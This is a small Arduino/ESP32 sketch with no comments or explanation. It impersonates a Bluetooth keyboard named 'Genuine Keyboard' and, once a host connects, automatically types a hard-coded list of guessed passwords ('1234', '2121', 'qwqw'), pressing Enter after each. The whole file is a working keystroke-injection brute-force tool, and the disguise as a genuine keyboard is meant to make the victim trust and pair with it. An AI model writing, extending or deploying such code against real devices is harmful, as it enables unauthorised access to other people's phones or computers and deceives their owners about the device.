#include <Arduino.h>
#include <BleKeyboard.h>
#include "ble_keyboard.h"

BleKeyboard bleKeyboard("Genuine Keyboard", "Jarvis-Security", 100);
bool typedOnce = false;

String passwordList[] = {"1234","2121","qwqw"};
int passwordCount = 3;

void typeSlowly(String text) {
    for(int i = 0; i < text.length(); i++) {
        bleKeyboard.write(text[i]);
        delay(12);
    }
}

void initBLE() {
    Serial.begin(115200);
    bleKeyboard.begin();
}

void runBLE() {
    if (bleKeyboard.isConnected()) {
        if (!typedOnce) {
            delay(2000);

            for (int i = 0; i < passwordCount; i++) {
                typeSlowly(passwordList[i]);
                bleKeyboard.write(KEY_RETURN);
                delay(1200);
            }

            typedOnce = true;
        }
    } else {
        typedOnce = false;
    }
}